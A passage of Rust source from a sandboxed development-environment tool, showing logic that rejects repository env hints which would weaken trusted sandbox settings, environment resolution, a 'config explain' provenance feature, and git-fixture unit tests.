    hinted_placement_is_local: bool,
) -> Option<&'static str> {
    if !hinted_placement_is_local {
        return Some("placement");
    }
    for (field, rule) in HINT_FIELDS {
        let weakens = match rule {
            HintRule::Forbidden => match *field {
                "backend" => base.backend != hinted.backend,
                "default_backend" => base.default_backend != hinted.default_backend,
                "backend_chain" => base.backend_chain != hinted.backend_chain,
                _ => false,
            },
            HintRule::Floor => match *field {
                "enabled" => base.enabled && !hinted.enabled,
                "profile" => profile_rank(hinted.profile) < profile_rank(base.profile),
                "network" => network_rank(hinted.network) < network_rank(base.network),
                "file_access" => !matches!(
                    file_access_cmp(hinted.file_access, base.file_access),
                    Some(std::cmp::Ordering::Equal | std::cmp::Ordering::Greater)
                ),
                "devcontainer" => {
                    base.devcontainer == crate::config::DevcontainerMode::Off
                        && hinted.devcontainer == crate::config::DevcontainerMode::Auto
                }
                "on_missing" => {
                    on_missing_rank(hinted.on_missing) < on_missing_rank(base.on_missing)
                }
                "on_dormant" => {
                    on_dormant_rank(hinted.on_dormant) < on_dormant_rank(base.on_dormant)
                }
                "isolation_floor" => {
                    isolation_floor_rank(crate::sandbox_floor::floor_in_force(hinted, false))
                        < isolation_floor_rank(crate::sandbox_floor::floor_in_force(base, false))
                }
                "on_floor_miss" => {
                    on_floor_miss_rank(hinted.on_floor_miss)
                        < on_floor_miss_rank(base.on_floor_miss)
                }
                _ => false,
            },
            // An empty allow list is the universe, so emptying a trusted
            // non-empty list is the widest possible change, not a narrowing.
            HintRule::AllowList => {
                (hinted.network_allow.is_empty() && !base.network_allow.is_empty())
                    || hinted
                        .network_allow
                        .iter()
                        .any(|entry| !allow_entry_covered(entry, &base.network_allow))
            }
            HintRule::BlockList => base
                .network_block
                .iter()
                .any(|entry| !hinted.network_block.contains(entry)),
            HintRule::AddedList => match *field {
                "ports" => hinted.ports.iter().any(|entry| !base.ports.contains(entry)),
                "volumes" => hinted
                    .volumes
                    .iter()
                    .any(|(key, value)| base.volumes.get(key) != Some(value)),
                "mounts" => hinted
                    .mounts
                    .iter()
                    .any(|entry| !base.mounts.contains(entry)),
                "env_passthrough" => hinted
                    .env_passthrough
                    .iter()
                    .any(|entry| !base.env_passthrough.contains(entry)),
                _ => false,
            },
            HintRule::Limits => {
                !limit_is_not_raised(
                    base.limits.cpu.as_ref(),
                    hinted.limits.cpu.as_ref(),
                    parse_cpu_hundredths,
                    true,
                ) || !limit_is_not_raised(
                    base.limits.memory.as_ref(),
                    hinted.limits.memory.as_ref(),
                    parse_bytes,
                    true,
                ) || !limit_is_not_raised(
                    base.limits.cpu_total.as_ref(),
                    hinted.limits.cpu_total.as_ref(),
                    parse_cpu_hundredths,
                    true,
                ) || (base.limits.cpu_total.is_none() && hinted.limits.cpu_total.is_some())
                    || !limit_is_not_raised(
                        base.limits.memory_total.as_ref(),
                        hinted.limits.memory_total.as_ref(),
                        parse_bytes,
                        true,
                    )
                    || !limit_is_not_raised(
                        base.limits.memory_high.as_ref(),
                        hinted.limits.memory_high.as_ref(),
                        parse_bytes,
                        false,
                    )
                    || !limit_is_not_raised(
                        base.limits.memory_swap.as_ref(),
                        hinted.limits.memory_swap.as_ref(),
                        parse_bytes,
                        false,
                    )
                    || !limit_is_not_raised(
                        base.limits.memory_swap_total.as_ref(),
                        hinted.limits.memory_swap_total.as_ref(),
                        parse_bytes,
                        false,
                    )
            }
            HintRule::Opaque => match *field {
                "image" => base.image != hinted.image,
                "gpu" => base.gpu != hinted.gpu,
                "compose" => base.compose != hinted.compose,
                "auto_caches" => !base.auto_caches && hinted.auto_caches,
                "compiler_cache" => base.compiler_cache != hinted.compiler_cache,
                "init_script" => base.init_script != hinted.init_script,
                "nix_daemon" => base.nix_daemon != hinted.nix_daemon,
                "inject_devshell" => !base.inject_devshell && hinted.inject_devshell,
                "failover" => base.failover != hinted.failover,
                "oci_host" => base.oci_host != hinted.oci_host,
                "oci_runtime" => base.oci_runtime != hinted.oci_runtime,
                "remote" => serialized_field_changed(&base.remote, &hinted.remote),
                "vpn" => serialized_field_changed(&base.vpn, &hinted.vpn),
                "home" => serialized_field_changed(&base.home, &hinted.home),
                "git" => serialized_field_changed(&base.git, &hinted.git),
                _ => false,
            },
            HintRule::Neutral => false,
        };
        if weakens {
            return Some(hint_field_key(field));
        }
    }
    None
}

/// Resolve the full execution [`Environment`], honouring `approvals`. Env-name
/// precedence (most specific wins): `selected` → repo `.thegn.*` `env =` → the
/// branch-aware global default (`[sandbox] main_env` on the repo's primary
/// branch, else `default_env`) → implicit `"default"`. A repo `env =` is a
/// hint, honoured only when it does not weaken the clamped base; otherwise the
/// default env applies and a clamp event is recorded. The named-env overlay is
/// user-configured and applies on top of the clamped repo base.
pub fn resolve_environment(
    cfg: &Config,
    repo_root: &Path,
    loc: &GitLoc,
    worktree: &Path,
    selected: &crate::sandbox_pin::EnvSelection,
    approvals: &Approvals,
) -> (Environment, ResolvedRepoSandbox) {
    resolve_environment_with_primary_probe(
        cfg,
        repo_root,
        loc,
        worktree,
        selected,
        approvals,
        true,
        &crate::config::load_repo_overlay,
    )
}

/// Resolve an environment without probing Git for the primary branch. This is
/// for event-loop preflight checks: on a cold branch cache it treats a linked
/// checkout as a feature branch rather than running a Git subprocess.
pub fn resolve_environment_loop_safe(
    cfg: &Config,
    repo_root: &Path,
    loc: &GitLoc,
    worktree: &Path,
    selected: &crate::sandbox_pin::EnvSelection,
    approvals: &Approvals,
) -> (Environment, ResolvedRepoSandbox) {
    resolve_environment_with_primary_probe(
        cfg,
        repo_root,
        loc,
        worktree,
        selected,
        approvals,
        false,
        &crate::config::load_repo_overlay,
    )
}

#[allow(clippy::too_many_arguments)]
fn resolve_environment_with_primary_probe(
    cfg: &Config,
    repo_root: &Path,
    loc: &GitLoc,
    worktree: &Path,
    selected: &crate::sandbox_pin::EnvSelection,
    approvals: &Approvals,
    allow_primary_probe: bool,
    load_overlay: &dyn Fn(&Path) -> Option<crate::config::RepoConfigFile>,
) -> (Environment, ResolvedRepoSandbox) {
    // One overlay read serves both the clamped `[sandbox]` table and the `env =`
    // hint: reading it per consumer doubled the discovery, read and parse when
    // there was no nonblank explicit env selection, and let the two halves come
    // from different file states.
    let (repo_env, repo_overlay) = match load_overlay(repo_root) {
        Some(overlay) => (overlay.env, Some(overlay.sandbox)),
        None => (String::new(), None),
    };
    let ResolvedRepoSandbox {
        sandbox: base,
        mut events,
        pending,
    } = resolve_repo_sandbox_with_overlay(cfg, repo_root, approvals, repo_overlay);
    let pick = |s: &str| {
        let t = s.trim();
        (!t.is_empty()).then(|| t.to_string())
    };
    // The global default env is branch-aware: a worktree on the repo's PRIMARY
    // branch defaults to `[sandbox] main_env` (when set), every other branch to
    // `default_env`. The workspace-ROOT/home checkout (`worktree == repo_root`)
    // always takes `main_env` regardless of its branch — it's the canonical host
    // checkout `main_env` targets and can't be provisioned to a remote (a feature
    // branch checked out there still runs locally); only linked feature WORKTREES
    // follow the branch rule. The git read is skipped for the root checkout and
    // when `main_env` is empty, so non-opted-in repos keep the plain `default_env`
    // path.
    let is_root_checkout = matches!(loc, GitLoc::Local(_)) && worktree == repo_root;
    let on_primary_branch = allow_primary_probe
        && !is_root_checkout
        && !base.main_env.trim().is_empty()
        && worktree_on_primary_branch(repo_root, worktree, loc);
    let on_primary = worktree_uses_main_env(&base.main_env, is_root_checkout, on_primary_branch);
    let default_env = pick_default_env(&base.main_env, &base.default_env, on_primary);
    let (name, source) = if let Some(name) = selected.name.as_deref().and_then(pick) {
        (name, EnvPick::Selected)
    } else if let Some(name) = pick(&repo_env) {
        (name, EnvPick::RepoHint)
    } else if let Some(name) = pick(&default_env) {
        (name, EnvPick::Default)
    } else {
        ("default".to_string(), EnvPick::Implicit)
    };

    let resolve_named = |name: String| match cfg.env.get(&name) {
        None => {
            // Two cases share the Local fallback but must NOT be conflated:
            //   * `name == "default"` — nothing was selected. The implicit env;
            //     today's behavior exactly (name coerced to "default").
            //   * `name != "default"` — a real selection (per-worktree pin, repo
            //     `.thegn.*` overlay, or `default_env`) that doesn't resolve to an
            //     `[env.<name>]` table. Still fall back to Local for graceful
            //     degradation, but PRESERVE the requested name and flag the
            //     mismatch so the caller can surface it (halt/degrade + the
            //     `provider_degraded` notification) instead of silently opening a
            //     local shell. The old code coerced this to "default" too, which
            //     is exactly why a selected provider env vanished without a trace.
            let unresolved = name != "default";
            if unresolved {
                crate::config::config_warn(&format!(
                    "execution environment {name:?} is not defined under [env.{name}] or is dev-channel only; using the default"
                ));
            }
            let data = crate::config::data_mode_from_remote(base.remote.mode);
            Environment {
                name: if unresolved { name } else { "default".into() },
                placement: crate::sandbox::placement_from_loc(&base, loc),
                sandbox: base.clone(),
                data,
                unresolved_selection: unresolved,
            }
        }
        Some(envc) => {
            let mut sb = base.clone();
            let env_set_backend = envc.sandbox.backend.is_some();
            envc.sandbox.clone().apply(&mut sb);
            let mut placement =
                crate::envbuild::build_env_placement(&name, envc, &sb, loc, worktree, repo_root);
            if managed_placement_defaults_none(&placement, env_set_backend) {
                sb.backend = crate::config::SandboxBackend::None;
            }
            // A host-pinned ssh env (`[env.*] host = "name"`) reaches the box
            // exactly as the control plane does — via the `[host.*.ssh]` config
            // (transport, ProxyCommand, identity, …). Without this the pane is
            // built from the env's own (usually empty) ssh table, defaulting to
            // mosh with no ProxyCommand — which dies "mosh failed" on a host
            // that has no mosh. Pin the pane to the host's placement.
            if matches!(envc.placement, crate::config::PlacementMode::Ssh)
                && !envc.host.trim().is_empty()
                && let Some(binding) = cfg.resolve_host_binding(&name, envc)
                && let crate::host::Reach::Ssh(p) = binding.reach
            {
                placement = crate::placement::Placement::Ssh(p);
            }
            Environment {
                name,
                placement,
                sandbox: sb,
                data: envc.data,
                unresolved_selection: false,
            }
        }
    };
    let env = resolve_named(name.clone());
    let env = if source == EnvPick::RepoHint
        && Some(&name) != pick(&default_env).as_ref()
        && cfg.env.contains_key(&name)
        && let Some(key) = repo_hint_weakens(&base, &env.sandbox, env.placement.is_local())
    {
        let reason = format!(
            "repo env `{name}` would weaken {key}; ignored — select it for this worktree explicitly, or grant it in your own config"
        );
        events.push(ClampEvent::deny(
            TrustLevel::Repo,
            "env",
            RepoFieldRule::Forbidden,
            json!(name),
            reason.clone(),
        ));
        crate::config::config_warn(&reason);
        resolve_named(pick(&default_env).unwrap_or_else(|| "default".to_string()))
    } else {
        env
    };
    let mut env = env;
    if let Some(profile) = selected.profile {
        env.sandbox.profile = profile;
    }
    (
        env,
        ResolvedRepoSandbox {
            sandbox: base,
            events,
            pending,
        },
    )
}

// ---------------------------------------------------------------------------
// `config explain <key>` — provenance by cold-path layer replay. Snapshot the
// config after each layer, diff at the dotted key, report the origin. Uniform
// across typed overlays, profile deep-merge, env, and `--set`; zero hot-path
// cost (this runs only for the CLI).
// ---------------------------------------------------------------------------

use crate::config::EnvSource;

/// The provenance of one config key.
pub struct KeyOrigin {
    pub key: String,
    /// Effective value (JSON), or `null` if the key path doesn't resolve.
    pub value: serde_json::Value,
    /// Whether the dotted key resolves to a value (a JSON `null` still counts).
    pub found: bool,
    /// The most-specific layer that set the effective value.
    pub origin: TrustLevel,
    /// The value at each layer (label, json) for a full trace.
    pub trace: Vec<(TrustLevel, serde_json::Value)>,
}

/// Turn a dotted key (`sandbox.network_allow`) into a JSON pointer
/// (`/sandbox/network_allow`).
pub(crate) fn dotted_to_pointer(key: &str) -> String {
    let mut p = String::new();
    for seg in key.split('.') {
        p.push('/');
        p.push_str(&seg.replace('~', "~0").replace('/', "~1"));
    }
    p
}

/// Preference layers `explain` replays, read, validated and serialized once.
pub struct ExplainLayers {
    stages: [(TrustLevel, serde_json::Value); 5],
    config: Config,
    /// The config file's raw table (after compat normalization), for "does the file name this key".
    file_raw: serde_json::Value,
}

impl ExplainLayers {
    /// The preference-only answer for `key`; repository layers are not applied.
    pub fn origin(&self, key: &str) -> KeyOrigin {
        let ptr = dotted_to_pointer(key);
        let stages = self
            .stages
            .iter()
            .map(|(trust, cfg)| {
                (
                    *trust,
                    cfg.pointer(&ptr)
                        .cloned()
                        .unwrap_or(serde_json::Value::Null),
                )
            })
            .collect::<Vec<_>>();
        // Origin = the last stage whose value differs from the previous stage.
        let mut origin = TrustLevel::Builtin;
        for i in 1..stages.len() {
            if stages[i].1 != stages[i - 1].1 {
                origin = stages[i].0;
            }
        }
        let value = stages
            .last()
            .map(|(_, value)| value.clone())
            .unwrap_or(serde_json::Value::Null);
        KeyOrigin {
            key: key.to_string(),
            value,
            found: self
                .stages
                .last()
                .is_some_and(|(_, config)| config.pointer(&ptr).is_some()),
            origin,
            trace: stages,
        }
    }

    /// Explain a key with its repository-specific workspace and repo overlays.
    pub fn origin_for_repo(&self, key: &str, repo_root: Option<&Path>) -> KeyOrigin {
        self.origin_for_repo_with_approvals(key, repo_root, &Approvals::deny_all())
    }

    /// Explain a repository key using the host's persisted repo approvals.
    pub fn origin_for_repo_with_approvals(
        &self,
        key: &str,
        repo_root: Option<&Path>,
        approvals: &Approvals,
    ) -> KeyOrigin {
        let mut origin = self.origin(key);
        let Some(repo_root) = repo_root else {
            return origin;
        };
        let workspace = self.config.workspace_overlay(repo_root);
        let mut workspace_config = self.config.clone();
        let selected_overlay = match workspace {
            crate::workspace_overlay::WorkspaceOverlay::Selected { overlay, .. } => {
                if !overlay.merge_queue.is_empty() {
                    workspace_config.merge_queue = self.config.repo_merge_queue(repo_root);
                }
                if !overlay.pr_queue.is_empty() {
                    workspace_config.pr_queue = self.config.repo_pr_queue(repo_root);
                }
                if !overlay.ci.is_empty() {
                    workspace_config.ci = self.config.repo_ci(repo_root);
                }
                workspace_config.merge = self.config.repo_merge(repo_root);
                workspace_config.git = self.config.repo_git(repo_root);
                workspace_config
                    .sandbox
                    .mounts
                    .extend(overlay.sandbox_mounts.iter().cloned());
                true
            }
            _ => false,
        };
        let base = serde_json::to_value(&self.config).unwrap_or_default();
        let mut workspace_value = serde_json::to_value(&workspace_config).unwrap_or_default();
        let pointer = dotted_to_pointer(key);
        let before = base
            .pointer(&pointer)
            .cloned()
            .unwrap_or(serde_json::Value::Null);
        let after = workspace_value
            .pointer(&pointer)
            .cloned()
            .unwrap_or(serde_json::Value::Null);
        if selected_overlay && before != after {
            origin.found = workspace_value.pointer(&pointer).is_some();
            origin.value = after.clone();
            origin.origin = TrustLevel::Workspace;
            origin.trace.push((TrustLevel::Workspace, after));
        }
        if key == "sandbox" || key.starts_with("sandbox.") {
            if let Some(mounts) = workspace_value
                .pointer_mut("/sandbox/mounts")
                .and_then(serde_json::Value::as_array_mut)
            {
                for mount in mounts {
                    if let Some(raw) = mount.as_str() {
                        let expanded = match raw.split_once(':') {
                            Some((host, options)) => {
                                format!("{}:{options}", crate::util::expand_tilde(host))
                            }
                            None => crate::util::expand_tilde(raw),
                        };
                        *mount = serde_json::Value::String(expanded);
                    }
                }
            }
            if let Some(current) = origin.value.as_str() {
                let expanded = match current.split_once(':') {
                    Some((host, options)) => {
                        format!("{}:{options}", crate::util::expand_tilde(host))
                    }
                    None => crate::util::expand_tilde(current),
                };
                if key.starts_with("sandbox.mounts.") {
                    origin.value = serde_json::Value::String(expanded);
                }
            }
            let profile_sandbox = self.config.active_profile().map(|profile| {
                let mut sandbox = self.config.sandbox.clone();
                profile.sandbox.clone().apply(&mut sandbox);
                sandbox
            });
            if let Some(profile_sandbox) = profile_sandbox {
                let mut profile_value = workspace_value.clone();
                if let Some(sandbox) = profile_value.get_mut("sandbox") {
                    *sandbox = serde_json::to_value(profile_sandbox).unwrap_or_default();
                }
                let profile_key = profile_value
                    .pointer(&pointer)
                    .cloned()
                    .unwrap_or(serde_json::Value::Null);
                if profile_key != origin.value && !key.starts_with("sandbox.mounts.") {
                    origin.value = profile_key.clone();
                    origin.origin = TrustLevel::Profile;
                    origin.trace.push((TrustLevel::Profile, profile_key));
                }
            }
            let repo_sandbox = resolve_repo_sandbox(&self.config, repo_root, approvals).sandbox;
            if let Some(sandbox) = workspace_value.get_mut("sandbox") {
                *sandbox = serde_json::to_value(repo_sandbox).unwrap_or_default();
            }
            let repo_value = workspace_value
                .pointer(&pointer)
                .cloned()
                .unwrap_or(serde_json::Value::Null);
            let has_repo_sandbox = crate::config::load_repo_overlay(repo_root)
                .is_some_and(|overlay| !overlay.sandbox.is_empty());
            if repo_value != origin.value && has_repo_sandbox {
                origin.found = workspace_value.pointer(&pointer).is_some();
                origin.value = repo_value.clone();
                origin.origin = TrustLevel::Repo;
                origin.trace.push((TrustLevel::Repo, repo_value));
            }
        } else if key.starts_with("notifications.") {
            let effective = self.config.effective_notifications(Some(repo_root));
            let mut effective_value = serde_json::to_value(&self.config).unwrap_or_default();
            effective_value["notifications"] = serde_json::to_value(effective).unwrap_or_default();
            let value = effective_value
                .pointer(&pointer)
                .cloned()
                .unwrap_or(serde_json::Value::Null);
            if value != origin.value {
                origin.found = effective_value.pointer(&pointer).is_some();
                origin.value = value.clone();
                origin.origin = TrustLevel::Repo;
                origin.trace.push((TrustLevel::Repo, value));
            }
        } else if key.starts_with("ci.") {
            let effective = self.config.repo_ci(repo_root);
            let mut effective_value = serde_json::to_value(&self.config).unwrap_or_default();
            effective_value["ci"] = serde_json::to_value(effective).unwrap_or_default();
            let value = effective_value
                .pointer(&pointer)
                .cloned()
                .unwrap_or(serde_json::Value::Null);
            if value != origin.value {
                origin.found = effective_value.pointer(&pointer).is_some();
                origin.value = value.clone();
                origin.origin = TrustLevel::Workspace;
                origin.trace.push((TrustLevel::Workspace, value));
            }
        }
        origin
    }

    /// Whether the config file itself names `key` (a table path).
    pub fn file_sets(&self, key: &str) -> bool {
        self.file_raw.pointer(&dotted_to_pointer(key)).is_some()
    }
}

/// Read and replay the config layers used by `config explain` once.
pub fn explain_layers(
    env: &dyn EnvSource,
    cli_overrides: &[String],
    path: Option<std::path::PathBuf>,
) -> Result<ExplainLayers, String> {
    // L0: built-in defaults.
    let defaults = Config::default();
    // L1: file (serde fills defaults, so this is defaults+file).
    let explicit = path.is_some();
    let file = path.unwrap_or_else(Config::base_source_path);
    let s = match std::fs::read_to_string(&file) {
        Ok(s) => s,
        Err(e) if e.kind() == std::io::ErrorKind::NotFound => String::new(),
        Err(_) => return Err("config source is unreadable; nothing can be explained".into()),
    };
    // A second instance's `overlay.toml` is merged over the shared base.
    let s = match Config::instance_overlay_path().filter(|p| !explicit && p.is_file()) {
        Some(overlay) => {
            let overlay_bytes = std::fs::read(&overlay).map_err(|_| {
                "instance overlay is unreadable; nothing can be explained".to_string()
            })?;
            let merged = Config::merge_instance_overlay(Some(s.as_bytes()), &overlay_bytes)
                .map_err(|_| {
                    "instance overlay is not valid TOML; nothing can be explained".to_string()
                })?;
            String::from_utf8(merged).map_err(|_| {
                "instance overlay is not valid TOML; nothing can be explained".to_string()
            })?
        }
        None => s,
    };
    let normalized = crate::config_compat::normalize(&s)
        .map_err(|_| "config source is not valid TOML; nothing can be explained".to_string())?;
    // The same raw schema walk admission runs, so a tolerant serde fallback
    // (a warn-and-default enum, an ignored unknown key) cannot hide a value.
    let raw: toml::Value = toml::from_str(&normalized.body)
        .map_err(|_| "config source is not valid TOML; nothing can be explained".to_string())?;
    let raw_json = serde_json::to_value(raw).map_err(|_| {
        "config source violates the configuration schema; nothing can be explained".to_string()
    })?;
    // The SAME layer policy admission uses: after the unknown-key split a
    // config with an unknown non-security key starts and `config validate`
    // warns, so explain must not be the one consumer that refuses it.
    if !crate::config_validate::validate_config_layer_schema_value(&raw_json)
        .0
        .is_empty()
    {
        return Err(
            "config source violates the configuration schema; nothing can be explained".into(),
        );
    }
    let file_cfg: Config = toml::from_str(&normalized.body).map_err(|_| {
        "config source violates the configuration schema; nothing can be explained".to_string()
    })?;
    // L2: + profile overlay. A selected overlay that exists must apply.
    let mut profile_cfg = file_cfg.clone();
    if let Some(pfile) = Config::profile_overlay_path(env) {
        match std::fs::read_to_string(&pfile) {
            Ok(ps) => Config::apply_toml_overlay(&mut profile_cfg, &ps).map_err(|_| {
                "selected profile overlay cannot be applied; nothing can be explained".to_string()
            })?,
            Err(e) if e.kind() == std::io::ErrorKind::NotFound => {}
            Err(_) => {
                return Err(
                    "selected profile overlay is unreadable; nothing can be explained".into(),
                );
            }
        }
    }
    // L3: + env.
    let mut env_cfg = profile_cfg.clone();
    crate::config::env_overlay(env).apply(&mut env_cfg);
    for pair in crate::env_contract::generic_env_pairs(env) {
        let (key, value) = pair.split_once('=').unwrap_or((pair.as_str(), ""));
        Config::apply_override_str(&mut env_cfg, key, value).map_err(|_| {
            format!(
                "{} cannot be applied; nothing can be explained",
                crate::env_contract::generic_env_name(key)
            )
        })?;
    }
    // L4: + `--set`, then post-process (the effective config).
    let mut flag_cfg = env_cfg.clone();
    for ov in cli_overrides {
        let Some((k, v)) = ov.split_once('=') else {
            return Err("--set override is not key=value; nothing can be explained".into());
        };
        Config::apply_override_str(&mut flag_cfg, k, v).map_err(|_| {
            "--set override cannot be applied; nothing can be explained".to_string()
        })?;
    }
    flag_cfg.post_process();

    Ok(ExplainLayers {
        stages: [
            (
                TrustLevel::Builtin,
                serde_json::to_value(defaults).unwrap_or_default(),
            ),
            (
                TrustLevel::UserGlobal,
                serde_json::to_value(file_cfg).unwrap_or_default(),
            ),
            (
                TrustLevel::Profile,
                serde_json::to_value(profile_cfg).unwrap_or_default(),
            ),
            (
                TrustLevel::Runtime,
                serde_json::to_value(env_cfg).unwrap_or_default(),
            ),
            (
                TrustLevel::Runtime,
                serde_json::to_value(&flag_cfg).unwrap_or_default(),
            ),
        ],
        config: flag_cfg,
        file_raw: raw_json,
    })
}

/// Explain how `key` resolves through the config layers (defaults → file →
/// profile → env → `--set`), followed by the workspace and repo layers when a
/// repository root is supplied. Repo sandbox values follow the trust clamp in
/// [`resolve_repo_sandbox`].
///
/// The file and profile layers go through the same compatibility
/// normalization as admission. An existing source that cannot be read,
/// normalized, or parsed — or a selected profile overlay that cannot be
/// applied — is an `Err`: explain never reports a Builtin/default origin that
/// a hidden failure manufactured. Only a missing file is an empty layer. A
/// `--set` override that is malformed or cannot be applied is an `Err` too, for
/// the same reason: silently dropping it would report the wrong origin.
pub fn explain(
    env: &dyn EnvSource,
    cli_overrides: &[String],
    path: Option<std::path::PathBuf>,
    key: &str,
    repo_root: Option<&Path>,
) -> Result<KeyOrigin, String> {
    Ok(explain_layers(env, cli_overrides, path)?.origin_for_repo(key, repo_root))
}

/// Explain a key with an explicit repository approval set.
pub fn explain_with_approvals(
    env: &dyn EnvSource,
    cli_overrides: &[String],
    path: Option<std::path::PathBuf>,
    key: &str,
    repo_root: Option<&Path>,
    approvals: &Approvals,
) -> Result<KeyOrigin, String> {
    Ok(explain_layers(env, cli_overrides, path)?
        .origin_for_repo_with_approvals(key, repo_root, approvals))
}

/// Explain from an already admitted effective config, preserving launch
/// overrides and the host-captured workspace binding identities.
pub fn explain_loaded(
    env: &dyn EnvSource,
    cli_overrides: &[String],
    path: Option<std::path::PathBuf>,
    key: &str,
    repo_root: Option<&Path>,
    config: &Config,
    approvals: &Approvals,
) -> Result<KeyOrigin, String> {
    let mut layers = explain_layers(env, cli_overrides, path)?;
    layers.config = config.clone();
    layers.stages[4].1 = serde_json::to_value(config).unwrap_or_default();
    Ok(layers.origin_for_repo_with_approvals(key, repo_root, approvals))
}

impl TrustLevel {
    /// Human label (public for renderers).
    pub fn as_str(self) -> &'static str {
        self.label()
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::config::SandboxConfig;

    fn base() -> SandboxConfig {
        SandboxConfig::default()
    }

    fn overlay() -> SandboxOverlay {
        SandboxOverlay::default()
    }

    #[test]
    fn primary_branch_verdict_matches_head_against_the_default_branch() {
        assert_eq!(
            primary_branch_verdict(Ok("main".into()), Ok("main".into())),
            Ok(true)
        );
        assert_eq!(
            primary_branch_verdict(Ok(" main ".into()), Ok("main".into())),
            Ok(true)
        );
        assert_eq!(
            primary_branch_verdict(Ok("feature".into()), Ok("main".into())),
            Ok(false)
        );
    }

    #[test]
    fn primary_branch_verdict_treats_a_detached_head_as_not_primary_without_needing_a_default() {
        let head = Err(GitTextError::Failed(GitOutcome::Exit {
            code: Some(1),
            stderr_tail: String::new(),
        }));
        assert_eq!(primary_branch_verdict(head, Err("boom".into())), Ok(false));
    }

    #[test]
    fn primary_branch_verdict_refuses_an_unreadable_head() {
        let timeout = primary_branch_verdict(
            Err(GitTextError::Failed(GitOutcome::Timeout)),
            Ok("main".into()),
        );
        assert!(timeout.is_err_and(|why| why.contains("could not read HEAD")));

        assert!(
            primary_branch_verdict(Err(GitTextError::InvalidUtf8), Ok("main".into()),).is_err()
        );
        assert!(
            primary_branch_verdict(
                Err(GitTextError::Failed(GitOutcome::Exit {
                    code: Some(128),
                    stderr_tail: "fatal: not a git repository".into(),
                })),
                Ok("main".into()),
            )
            .is_err()
        );
    }

    #[test]
    fn primary_branch_verdict_surfaces_an_unreadable_default_branch() {
        assert_eq!(
            primary_branch_verdict(Ok("main".into()), Err("could not read origin HEAD".into())),
            Err("could not read origin HEAD".into())
        );
    }

    #[test]
    fn primary_branch_verdict_empty_head_is_not_primary() {
        assert_eq!(
            primary_branch_verdict(Ok(String::new()), Ok("main".into())),
            Ok(false)
        );
    }

    fn primary_git(dir: &Path, args: &[&str]) {
        let status = crate::util::git_cmd(dir).args(args).status().unwrap();
        assert!(status.success(), "git {args:?} failed with {status}");
    }

    fn primary_fixture() -> (tempfile::TempDir, tempfile::TempDir) {
        let repo = tempfile::tempdir().unwrap();
        primary_git(repo.path(), &["init", "-q"]);
        primary_git(
            repo.path(),
            &["config", "user.email", "test@example.invalid"],
        );
        primary_git(repo.path(), &["config", "user.name", "thegn-test"]);
        std::fs::write(repo.path().join("file"), "fixture\n").unwrap();
        primary_git(repo.path(), &["add", "file"]);
        primary_git(
            repo.path(),
            &[
                "-c",
                "commit.gpgsign=false",
                "commit",
                "-q",
                "-m",
                "fixture",
            ],
        );
        primary_git(repo.path(), &["branch", "-M", "main"]);
        primary_git(repo.path(), &["branch", "feature"]);
        primary_git(repo.path(), &["checkout", "-q", "--detach", "HEAD"]);
        let worktree = tempfile::tempdir().unwrap();
        primary_git(
            repo.path(),
            &[
                "worktree",
                "add",
                "-q",
                worktree.path().to_str().unwrap(),
                "main",
            ],
        );
        primary_git(
            repo.path(),
            &["update-ref", "refs/remotes/origin/main", "HEAD"],
        );
        primary_git(
            repo.path(),
            &[
                "symbolic-ref",
                "refs/remotes/origin/HEAD",
                "refs/remotes/origin/main",
            ],
        );
        (repo, worktree)
    }

    fn clear_primary_branch_memo() {
        if let Some(memo) = PRIMARY_BRANCH_MEMO.get() {
            memo.lock()
                .unwrap_or_else(|error| error.into_inner())
                .clear();
        }
    }

    #[test]
    fn primary_branch_check_memoises_file_prints_without_probe_spawns() {
        let (repo, worktree) = primary_fixture();
        clear_primary_branch_memo();
        let loc = GitLoc::Local(worktree.path().to_path_buf());
        let head_calls = std::cell::Cell::new(0_u32);
        let default_calls = std::cell::Cell::new(0_u32);
        let head_probe = || {
            head_calls.set(head_calls.get() + 1);
            (
                loc.git_text(&["symbolic-ref", "--quiet", "--short", "HEAD"]),
                true,
            )
        };
        let default_probe = || {
            default_calls.set(default_calls.get() + 1);
            (crate::worktree::default_branch_checked(repo.path()), true)
        };
        for _ in 0..50 {
            assert!(worktree_on_primary_branch_with_probe(
                repo.path(),
                worktree.path(),
                &loc,
                &head_probe,
                &default_probe,
            ));
        }
        assert_eq!(head_calls.get(), 0);
        assert_eq!(default_calls.get(), 0);
    }

    #[test]
    fn primary_branch_memo_invalidates_when_worktree_head_changes() {
        let (repo, worktree) = primary_fixture();
        clear_primary_branch_memo();
        let loc = GitLoc::Local(worktree.path().to_path_buf());
        assert!(worktree_on_primary_branch(
            repo.path(),
            worktree.path(),
            &loc
        ));
        primary_git(worktree.path(), &["switch", "-q", "feature"]);
        assert!(!worktree_on_primary_branch(
            repo.path(),
            worktree.path(),
            &loc
        ));
    }

    #[test]
    fn primary_branch_memo_invalidates_when_origin_head_changes() {
        let (repo, worktree) = primary_fixture();
        clear_primary_branch_memo();
        let loc = GitLoc::Local(worktree.path().to_path_buf());
        assert!(worktree_on_primary_branch(
            repo.path(),
            worktree.path(),
            &loc
        ));
        primary_git(repo.path(), &["branch", "trunk"]);
        primary_git(
            repo.path(),
            &["update-ref", "refs/remotes/origin/trunk", "HEAD"],
        );
        primary_git(
            repo.path(),
            &[
                "symbolic-ref",
                "refs/remotes/origin/HEAD",
                "refs/remotes/origin/trunk",
            ],
        );
        assert!(!worktree_on_primary_branch(
            repo.path(),
            worktree.path(),
            &loc
        ));
        primary_git(
            repo.path(),
            &[
                "symbolic-ref",
                "refs/remotes/origin/HEAD",
                "refs/remotes/origin/main",
            ],
        );
        assert!(worktree_on_primary_branch(
            repo.path(),
            worktree.path(),
            &loc
        ));
    }

    #[test]
    fn primary_branch_check_treats_detached_head_as_non_primary() {
        let (repo, worktree) = primary_fixture();
        clear_primary_branch_memo();
        let loc = GitLoc::Local(worktree.path().to_path_buf());
        primary_git(worktree.path(), &["checkout", "-q", "--detach", "HEAD"]);
        assert!(!worktree_on_primary_branch(
            repo.path(),
            worktree.path(),
            &loc
        ));
    }

    #[test]
    fn primary_branch_check_missing_or_plain_directory_skips_probes() {
        let base = tempfile::tempdir().unwrap();
        let missing = base.path().join("missing");
        let plain = base.path().join("plain");
        std::fs::create_dir(&plain).unwrap();
        let missing_loc = GitLoc::Local(missing.clone());
        let plain_loc = GitLoc::Local(plain.clone());
        let calls = std::cell::Cell::new(0_u32);
        let head_probe = || {
            calls.set(calls.get() + 1);
            (Ok("main".to_string()), true)
        };
        let default_probe = || {
            calls.set(calls.get() + 1);
            (Ok("main".to_string()), true)
        };
